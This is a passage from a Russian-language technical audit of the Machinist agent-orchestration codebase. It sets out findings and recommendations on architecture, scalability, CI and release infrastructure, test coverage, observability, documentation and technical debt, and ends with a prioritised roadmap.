| Пакеты с покрытием ниже 75% | `protocol` 54,9%, `sources` 71,9%, `fakeforge` 0% (тестовый двойник), `cmd/machinist` 37,1% |
| Самые медленные тесты | `e2e` 230 с, `runner` 73 с, `agentrunner` 38 с |
| `time.Sleep` в тестах / `t.Parallel()` | 31 / 0 |

<details>
<summary>Покрытие по пакетам (go test -cover, без -coverpkg)</summary>

| Пакет | Код / тесты (строк) | Покрытие |
|---|---|---|
| agentrunner | 1026 / 3181 | 87,7% |
| aichat | 584 / 291 | 84,6% |
| cli | 2255 / 3206 | 78,4% |
| config | 1428 / 1083 | 91,1% |
| controlplane | 8265 / 13997 | 85,5% |
| dockerrunner | 1038 / 1460 | 81,0% |
| engine | 2210 / 6805 | 86,0% |
| factory | 4082 / 5379 | 87,0% |
| forge | 1927 / 1016 | 82,1% |
| forgeauth | 85 / 271 | 100% |
| harness | 1139 / 626 | 88,1% |
| kuberunner | 988 / 1143 | 75,1% |
| protocol | 443 / 182 | 54,9% |
| runner | 2782 / 4224 | 80,7% |
| ship | 1607 / 1881 | 89,8% |
| sources | 2199 / 1804 | 71,9% |
| tickets | 8819 / 10186 | 80,3% (только SQLite) |
| triggers | 241 / 182 | 91,2% |
| updater | 343 / 458 | 85,4% |

</details>

---

## 1. Архитектура

**Граф зависимостей.** Циклов нет, слои идут сверху вниз:
- листья: `protocol`, `triggers`, `forge`, `updater`;
- `harness → protocol`;
- `tickets → config, harness, protocol`;
- `engine → factory, forge, protocol, runner, ship, tickets`;
- `controlplane` → 11 внутренних пакетов;
- `cli` — composition root.

Раннерные пакеты (`agentrunner`, `dockerrunner`, `kuberunner`, `runner`) не зависят от `tickets`, `engine` и `controlplane`: граница проходит строго через `protocol`. Это главная архитектурная сильная сторона.

**Проблемы:**

- **TA-1. Нет сервисного слоя, хранилище протекает в HTTP.**
  - В `controlplane` вызывается 79 разных методов `s.store.*`: 44 вызова в `tickets_http.go`, 18 в `mcp_http.go`.
  - `tickets.Ticket` с json-тегами (`tickets/store.go:259-340`) отдаётся в API как есть, то есть схема БД стала публичным контрактом.
  - Согласованность кэша движка обеспечивают сами хендлеры: после каждой мутации они вызывают `s.engine.UnpinThrough/UnpinBefore` (`run_http.go:259,273`, `tickets_http.go:658,672,854,884`, `mcp_http.go:984,1049`). Новый хендлер без этого вызова получит устаревшую конфигурацию.
  - Команды над тикетом реализованы трижды: REST `/api/v1/tickets`, Run API `/machinist/jobs` и MCP. См. также C-9 и C-15 в части I.
- **TA-2. Слой хранения зависит от предметной логики.** `tickets` импортирует `config` (`NormalizeLabels`, `IsPostgresURL`) и `harness`.
- **TA-3. ARCHITECTURE.md расходится с кодом.**
  - В списке пакетов нет `aichat`, `e2e` и `forge/livecheck`.
  - В таблице состояний нет `new`.
  - Про «CheckPRs каждую минуту» не сказано, что при ошибках работает backoff до 5 минут.
  - Gitea описана как единственный хостинг, хотя поддерживается и GitHub.
  - Мёртвое состояние `needs_you` осталось в уникальных индексах (`store.go:109,741`, `postgres.go:69,316`), а MCP при этом использует `needs_you` как производный статус (`mcp_http.go:36,687`). Это два смысла одного термина, и TERMINOLOGY.md их не различает.

## 2. Доменная модель и конкурентность

- **Решение** о следующем состоянии принимает одна чистая функция `engine.decide` (`engine.go:1298-1372`). Она вызывается колбэком внутри транзакции `Store.CompleteRun`. Это хороший паттерн.
- **TA-4. Запись переходов разбросана.**
  - `UPDATE tickets SET state=` встречается в 10 местах `store.go` и 5 местах `pulls.go`.
  - Защиту «из какого состояния можно перейти» каждый метод проверяет сам.
  - Состояния — строки без отдельного типа, таблицы допустимых переходов в коде нет.

  Отсюда находки T-5 и C-4 из части I.
- **TA-5. Два диалекта SQL — две истории схемы.**
  - SQLite: ad-hoc DDL с `IF NOT EXISTS` и около 30 вызовов `addColumns`, без версий.
  - PostgreSQL: 19 версионированных миграций под advisory lock.

  Синхронность держится только на тестах паритета, которые проверяют лишь CI job `postgres`. Расхождение уже есть: T-2 из части I. Время хранится как `TEXT` фиксированной ширины, без `timestamptz`.
- **TA-6. Состояние движка в памяти.**
  - Пины конфигурации (`pinned`, `runConfigs`, `engine.go:180-189,330-365`) не видны другой реплике. При перекрытии ревизий в Cloud Run `Complete` на не-лидере молча использует живую фабрику вместо закреплённой.
  - `pruneRunConfigs` работает только у лидера, поэтому у не-лидера `runConfigs` только растёт.
  - Fencing-токена у лидерской аренды нет: см. C-6 и T-13 из части I.
- **Сильная сторона:** время жизни горутин привязано к ctx/WaitGroup, бюджеты завершения подобраны под Cloud Run.

## 3. Масштабируемость и производительность

Оценка по коду, без нагрузочного замера:
- **SQLite:** единицы раннеров, десятки слотов, сотни активных задач.
- **PostgreSQL:** упирается в одного лидера и последовательный `CheckPRs`. При 1000 открытых PR раунд занимает больше 3 минут.
- **Горизонтальное масштабирование HTTP** не поддерживается: пины, rate limiter и forge-кэш живут в памяти.

| ID | Узкое место | Где | Рекомендация |
|---|---|---|---|
| TP-1 | У SQLite одно соединение (`SetMaxOpenConns(1)`). Чтения UI, `Stats` (грузит все задачи окна в Go) и claim прогонов идут в одну очередь. | `tickets/store.go:557`, `stats.go:44` | Отдельный read-only пул (WAL это позволяет), записи оставить в одном соединении. |
| TP-2 | Каждый свободный **слот** опрашивает control plane раз в 2 с, без long-poll. Каждый опрос — UPSERT в `runners` плюс `ClaimRun`, а тот сканирует очередь через `LIMIT/OFFSET` по 500 строк до 32 раз. 20 раннеров × 4 слота дают 40 записей в секунду. | `agentrunner/daemon.go:78,141-180`, `tickets/runners.go:79`, `store.go:2666-2736` | Long-poll или один опрос на раннер со списком слотов. Писать `RecordRunner` не чаще раза в N секунд. Фильтровать по `runs_on`/harness в SQL. |
| TP-3 | `getTicket` делает 8–9 запросов вне транзакции. `LatestCheckpoint` грузит BLOB `patch`/`worktree` (до 4 МиБ) ради трёх файлов спецификации. UI опрашивает его раз в 2 с. | `controlplane/tickets_http.go:166-225`, `store.go:996`, `web/src/job-page.jsx:19` | Отдельный запрос за `control_files`, ETag или 304, пагинация `Entries`/`Runs`. |
| TP-4 | `TicketsWithOpenPRs` без LIMIT, и множество монотонно растёт: в него входят failed и cancelled задачи с открытым PR. `CheckPRs` обходит их последовательно, минимум 1 запрос к хостингу на каждый. | `tickets/pulls.go:14`, `engine/pulls.go:141-156` | Ограниченный параллелизм по хостам, отсечение старых failed/cancelled, пакетные запросы списков PR. |
| TP-5 | N+1 в `pruneRunConfigs`: раз в секунду `Store.Run` на каждый закреплённый прогон. | `engine.go:367-397` | Хранить пины в БД (см. TA-6). |
| TP-6 | Списки без ограничения: `TicketsAwaitingRun`, `Runs`/`Entries` задачи, `ListBoardTickets`. | `store.go:1048,1611,2582` | LIMIT и пагинация. |
| TP-7 | Фронтенд: события прогона заново декодируются каждую секунду, опрос идёт и в скрытых вкладках. | см. F-1 и F-3 в части I | — |

## 4. Расширяемость

| Точка расширения | Состояние | Комментарий |
|---|---|---|
| Harness (claude/codex/pi/agy) | 🟢 | Интерфейс `harness.Harness` и реестр-map (`harness/harness.go:59-68`): новый агент — один файл. |
| Runner backend (local/docker/kube) | 🟢 | `agentrunner.Executor` с одним методом (`agentrunner/execute.go:11`), песочницы в отдельных пакетах. |
| Трекер задач | 🟢/🟡 | Интерфейс `sources.Tracker` хороший, но конфигурация привязана к `gitea_issues`. |
| Forge (Gitea/GitHub) | 🟡 | **TA-7.** Интерфейса нет: один `forge.Client` с 18 ветками `c.kind`, знание о видах хостинга разбросано по 13 файлам. В протоколе осталось legacy-поле `GiteaURL`. Добавление GitLab затронет около 13 файлов и fakeforge. Узкие интерфейсы `ship.Host` и хуки `engine.Options` частично помогают. |

## 5. Инженерная инфраструктура

### 5.1. Сильные стороны
- Минимум зависимостей, все без cgo: `CGO_ENABLED=0`, кросс-компиляция.
- GitHub Actions закреплены по полному SHA, `permissions: contents: read`, `persist-credentials: false`, у каждого job есть timeout.
- Воспроизводимая сборка: `-trimpath -buildvcs=false`, фиксированный mtime, `gzip -n`. Release и nightly собирают дважды и сравнивают результат.
- Закоммиченный `dist` проверяется в CI на актуальность. Я пересобрал его, и результат **совпал побайтно**.
- Отдельный обязательный job на PostgreSQL 16, сборка и тесты на Linux и macOS.
- Release проверяет, что тег annotated, совпадает с `GITHUB_SHA` и является предком `main`. `verify-release.sh` проверяет состав архивов.

### 5.2. Находки

| ID | Приоритет | Проблема | Где | Рекомендация |
|---|---|---|---|---|
| TR-1 | **P1** | **Релиз в форке сломан.** `release.sh` и `verify-release.sh` копируют и ожидают `README.md`, а в git лежит `README.MD`. На Linux-раннере `cp` упадёт. На macOS ошибка не видна, потому что ФС не чувствительна к регистру. PR-CI `release.sh` не запускает, так что поломка всплывёт только на теге или в nightly. **Подтверждено.** | `scripts/release.sh:41-44`, `scripts/verify-release.sh:42` | Вернуть имя `README.md` или поправить скрипты. Добавить сухой прогон `release.sh` и `verify-release.sh` в `ci.yml`. |
| TR-2 | **P1** | **Форк привязан к апстриму.** `machinist update` и `install.sh` скачивают бинарник из `owainlewis/machinist`, и бинарник форка молча заменяется апстримным. **Подтверждено.** `pages.yml` и `deploy-gke.yml` запускаются только при `github.repository == 'owainlewis/machinist'`, в форке это мёртвый код. Module path тоже апстримный. | `internal/updater/updater.go:23-24`, `install.sh:19` | Направить updater и install на репозиторий форка или запретить `update` в форке. Решить судьбу workflow апстрима. |
| TR-3 | P1 | Нет сканирования безопасности: `govulncheck`, CodeQL, dependency-review, `npm audit`/OSV, сканирования образов. | `.github/workflows/ci.yml` | Добавить `govulncheck ./...` (дёшево) и CodeQL для go и javascript. |
| TR-4 | P2 | Nightly публикуется без тестов и без проверки, что CI на этом SHA зелёный. В `deploy-gke.yml` такая проверка есть. | `.github/workflows/nightly.yml` | Проверять статус `ci.yml` по образцу `deploy-gke.yml`. |
| TR-5 | P2 | Цепочка поставки: нет подписи (cosign/minisign), SBOM и provenance. `install.sh` проверяет sha256 по файлу из того же релиза. См. R-17 и E-11 в части I. | `release.yml`, `install.sh` | `attest-build-provenance`, `sbom: true`, cosign keyless-подпись. |
| TR-6 | P2 | Корневой `Dockerfile` (all-in-one с codex и claude) в CI не собирается и почти дублирует `deploy/docker/Dockerfile`. Базовые образы закреплены тегами без digest. Dependabot не следит за Docker, `.github/site`, `CODEX_VERSION` и `CLAUDE_CODE_VERSION`. | `Dockerfile`, `.github/dependabot.yml` | Собирать образ в CI, убрать дубль, закрепить digest, добавить `package-ecosystem: docker`. |
| TR-7 | P3 | Линтеры: только gofmt, vet и staticcheck. Нет errcheck/gosec/bodyclose (golangci-lint), shellcheck/actionlint, `go mod tidy -diff`, ESLint с `react-hooks` для фронтенда. | `Justfile`, `ci.yml` | Добавить постепенно, начать с shellcheck и ESLint. |
| TR-8 | P3 | Удобство разработки: в `go.mod` нет `toolchain`, а CI жёстко требует go1.26.6. Локально стоит go1.27.5, то есть `just check` идёт на другой версии. `just check` дважды делает `npm ci` и не проверяет актуальность `dist`. `install.sh` и `scripts/install.sh` — дубли. | `go.mod`, `Justfile` | Добавить `toolchain go1.26.6`, сделать быстрый `check-fast` и такую же проверку `dist`, как в CI. |

## 6. Тестирование

**Сильные стороны:**
- **E2E.** Собирается реальный бинарник, работает поверх `fakeforge`: in-memory API Gitea/GHES и настоящий git через `git http-backend`.
- **Паритет PostgreSQL.** Тот же набор тестов запускается на PostgreSQL через `TEST_POSTGRES_URL`.
- **Фронтенд.** 35 тестовых файлов на `node --test` с jsdom.

| ID | Проблема | Рекомендация |
|---|---|---|
| TT-1 | Слабо покрыты `protocol` (54,9%) и `sources` (71,9%). Через `sources` идут intake и расписания, где найдены E-9, E-10 и E-13. | Добавить тесты на граничные случаи курсоров и обрезанных списков. |
| TT-2 | `fakeforge` (1547 строк) — фундамент E2E, но собственных тестов у него нет. | Добавить контрактные тесты: сравнить поведение fakeforge с `forge/livecheck`. |
| TT-3 | `forge/livecheck` против настоящей Gitea не запускается ни в одном workflow. | Ночной job с Gitea в контейнере. |
| TT-4 | PostgreSQL проверяется только на версии 16, и паритет видит только CI: локально тесты идут на SQLite. | Матрица PostgreSQL 14/17 и `just test-pg` с docker. |
| TT-5 | Нестабильность и скорость: 31 `time.Sleep`, ни одного `t.Parallel()`, 33 `time.Now()` в коде без инъекции часов. E2E идёт 230 с. | Инъекция clock в `agentrunner`/`runner`, ожидание по каналам вместо sleep, вынести e2e в отдельный job. |
| TT-6 | Покрытие считается по пакету, вклад e2e не виден. Браузерного E2E нет, визуальная проверка ручная. | `-coverpkg=./internal/...`. Позже — несколько smoke-тестов на Playwright для главных экранов. |

## 7. Эксплуатация и наблюдаемость

| ID | Приоритет | Проблема | Где | Рекомендация |
|---|---|---|---|---|
| TO-1 | P1 | **Метрик и трейсинга нет.** В коде и `go.mod` нет Prometheus, OpenTelemetry, expvar и pprof. Глубину очереди, истёкшие аренды и ошибки хостинга видно только по логам. | — | `/metrics`: очередь, активные прогоны, истёкшие аренды, ошибки и rate limit хостинга, лидерство, длительность шагов. |
| TO-2 | P1 | **`/healthz` всегда отвечает 200** и не проверяет БД. В Kubernetes одна и та же проба служит для startup, readiness и liveness. Если `public_url` не loopback, ответ без версии, а `deploy/kubernetes/deploy.py:14` и `docs/vm-deployment.md:184` ожидают поле `version`. **Подтверждено.** | `controlplane/server.go:713-719`, `deploy/kubernetes/control-plane/resources.yaml:109-125` | Разделить `/healthz` (liveness) и `/readyz` (ping БД и статус лидера), добавить `HEALTHCHECK` в Docker. |
| TO-3 | P1 | **Логи.** Около 66 мест `fmt.Fprintf(w, "machinist: …")` без уровней и без единых `ticket_id`/`run_id`. Аудит через `slog` пишется JSON-ом в тот же поток и только в лог, не в БД. | `engine`, `sources/tracker.go`, `controlplane/audit.go` | Перевести всё на `slog` с уровнями и атрибутами, аудит писать в отдельный поток или таблицу. |
| TO-4 | P1 | **Ошибка авторизации считается временной.** `IsTransient` относит `ErrorAuth` к временным ошибкам, поэтому отозванный `GITEA_TOKEN` повторяется бесконечно без подсказки, что делать. Это нарушает principles.md («точное исправление или следующая команда»). **Подтверждено.** | `forge/client.go:474-476` | Убрать `ErrorAuth` из временных ошибок, в сообщении 401/403 указывать, какой токен проверить. |
| TO-5 | P1 | При недоступной БД `Engine.Tick` каждую секунду пишет ошибку в лог, без backoff и без дедупликации. | `engine.go:427-436` | Backoff и сообщение «БД недоступна с …». |
| TO-6 | P0 | **Миграции и откат.** SQLite не версионируется (`schema_migrations` создаётся, но не используется). PostgreSQL не проверяет, что схема новее бинарника. Runbook отката (`vm-deployment.md:206-214`) не требует восстановить БД из бэкапа. | `tickets/store.go:212,561+`, `postgres.go:576-579` | Проверка «схема новее бинарника» с отказом стартовать, версии для SQLite, шаг восстановления в runbook. |
| TO-7 | P0 | **Бэкап и восстановление не описаны:** в `vm-deployment.md:218-222` три строки без команд. Для PostgreSQL ничего нет. Готовая логика есть в `deploy/kubernetes/deploy.py:25-38` (`integrity_check`). | `docs/` | Описать команды `sqlite3 .backup`/`VACUUM INTO`, `pg_dump`/`pg_restore` и проверку целостности. |
| TO-8 | P2 | В systemd-юнитах нет hardening: `NoNewPrivileges`, `ProtectSystem`, `PrivateTmp`, `TimeoutStopSec`, `StartLimit*`. Вместе с R-1 из части I это главный пробел VM-развёртывания. | `deploy/systemd/*.service` | Добавить директивы и отдельного пользователя для раннера. |
| TO-9 | P2 | Сообщения о потере раннера («Stopped after 3 attempts…») и о сбое хостинга не говорят, что проверить. Аренда длится 10 минут, и всё это время пользователь не видит, что раннер погиб. | `engine.go:475-477`, `engine/leases.go:10`, `forge/client.go:131-141` | Добавить подсказки и показывать в UI время последнего heartbeat раннера. |

**Что сделано хорошо:**
- строгий YAML (`KnownFields`, номер строки, подсказка);
- секреты не сериализуются;
- `reload` атомарен на уровне валидации;
- graceful shutdown с бюджетами;
- лидерство через таблицу аренд;
- в Kubernetes: non-root, read-only rootfs, `drop: ALL`, seccomp, лимиты ресурсов;
- бэкап SQLite перед rollout;
- rate limit хостинга с `Retry-After` и экспоненциальным backoff.

## 8. Документация

- **TD-1. Расхождения с кодом:**
  - `docs/configuration.md:144` утверждает, что Pi не подходит для `ai.harness`, а код (`config.go:425`) и `docs/ai-chat.md` его поддерживают;
  - якорь `reloading-without-a-restart` (`configuration.md:135`) стоит не у того раздела;
  - `vm-deployment.md:184` ожидает версию в `/healthz` (см. TO-2);
  - а также пункты из TA-3.
- **TD-2. Пробелы:**
  - нет troubleshooting;
  - нет runbook восстановления;
  - нет описания логов и наблюдаемости;
  - нет сводной таблицы переменных окружения: runner- и step-переменные `MACHINIST_*` разбросаны по документам;
  - `docs/README.md` не ссылается на `docs/designs/`.
- **TD-3. Терминология:**
  - в `docs/*` продукт называется «M-Factory», в `ARCHITECTURE.md` и `TERMINOLOGY.md` — «Machinist», и связь между названиями в TERMINOLOGY не зафиксирована;
  - документация на русском, а сообщения CLI и ошибок на английском;
  - `needs_you` используется в двух смыслах (см. TA-3).

## 9. Технический долг

| Горячая точка | Размер | Что предлагается |
|---|---|---|
| `tickets/store.go` | 3481 строка, 60 методов `Store` | Разделить по агрегатам: tickets, runs, gates, auth, migrations. Вынести таблицу переходов (TA-4). |
| `factory/factory.go` | 2012 строк, `resolvePresets` около 370 строк | Выделить `inherit.go` и `validate.go`. |
| `forge/client.go` | 1751 строка, 18 веток `kind` | Интерфейс `forge.Host` с реализациями `gitea.go` и `github.go` (TA-7). |
| `controlplane/tickets_http.go` и `mcp_http.go` | 1664 + 1393 строки | Общий слой команд над тикетом для REST, Run API и MCP (TA-1). |
| `engine.Complete` | около 200 строк с closure | Вынести в `engine/complete.go`, побочные эффекты сделать явными. |
| Схема БД | две независимые истории миграций | Версионированные миграции для обоих диалектов (TA-5). |
| Фронтенд | `job-page.jsx` 1119 строк, `settings-pages.jsx` 1077, нет TS и ESLint | Хуки `usePolling`/`useAction`, ESLint, постепенно JSDoc-типы или TS. |

## 10. Дорожная карта технических улучшений

**P0 — данные и целостность релиза:**
1. TR-1: починить `README.md` в release-скриптах и добавить сухой прогон релиза в CI.
2. TR-2: направить updater и install на форк.
3. TO-6 и TO-7: проверка версии схемы, версии миграций SQLite, документированный бэкап и восстановление.

**P1 — эксплуатация и безопасность поставки:**

4. TO-2: `/readyz` и корректные пробы.
5. TO-4 и TO-5: не считать ошибку авторизации временной, backoff при недоступной БД.
6. TO-3 и TO-1: структурированные логи на `slog`, затем `/metrics`.
7. TR-3: govulncheck и CodeQL в CI.
8. TP-2 и TP-3: снизить нагрузку от опроса раннеров и страницы задачи.

**P2 — архитектура:**

9. TA-1: сервисный слой команд над тикетом и DTO для API.
10. TA-4: явная машина состояний.
11. TA-6: пины конфигурации в БД.
12. TP-4: параллельный и ограниченный `CheckPRs`.
13. TR-4, TR-5, TR-6: проверка CI перед nightly, подпись и SBOM, сборка Docker в CI.

**P3 — сопровождаемость:**

14. TA-5: единая история миграций.
15. TA-7: интерфейс `forge.Host`.
16. TT-1 … TT-6: тесты.
17. TR-7, TR-8: линтеры и удобство разработки.
18. TD-1 … TD-3: документация.
